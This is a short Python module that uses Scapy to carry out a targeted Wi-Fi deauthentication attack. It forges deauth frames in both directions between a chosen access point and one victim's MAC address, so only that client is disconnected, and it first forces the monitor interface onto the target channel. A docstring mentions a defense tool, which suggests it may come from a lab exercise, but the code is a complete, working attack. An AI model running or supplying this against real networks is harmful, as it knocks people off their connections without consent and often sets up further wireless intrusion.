"""
Targeted deauth - unicast frames addressed only to the chosen victim, so
everyone else on the AP stays connected.
"""

from scapy.layers.dot11 import Dot11, Dot11Deauth, RadioTap
from scapy.sendrecv import sendp

from common.interfaces import set_channel


def deauth(mon_iface, bssid, victim_mac, channel, count=10):
    """
    Send `count` rounds of unicast deauth in both directions (AP->victim and
    victim->AP) so the client drops fast. Locks to the target channel first
    instead of assuming the radio is still where a previous action left it -
    another process (e.g. the defense tool's channel hopper) could have
    moved it since.
    """
    set_channel(mon_iface, channel)
    print(f"[*] Deauthing {victim_mac} from {bssid} on channel {channel} ({count} rounds)...")

    ap_to_victim = (
        RadioTap()
        / Dot11(addr1=victim_mac, addr2=bssid, addr3=bssid)
        / Dot11Deauth(reason=7)
    )
    victim_to_ap = (
        RadioTap()
        / Dot11(addr1=bssid, addr2=victim_mac, addr3=bssid)
        / Dot11Deauth(reason=7)
    )

    sendp([ap_to_victim, victim_to_ap], iface=mon_iface, count=count, inter=0.1, verbose=False)
    print("[+] Deauth burst sent.")
